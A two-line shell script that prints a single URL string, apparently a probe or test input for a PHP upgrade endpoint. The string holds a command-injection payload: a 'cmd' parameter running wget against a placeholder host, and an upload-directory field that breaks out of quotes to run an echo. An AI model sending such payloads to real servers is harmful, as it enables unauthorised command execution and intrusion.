#!/bin/sh
printf '%s\n' 'upgrade_handle.php?cmd=wget https://example.invalid/update&writeuploaddir&uploaddir=%27;echo%20probe;%27'
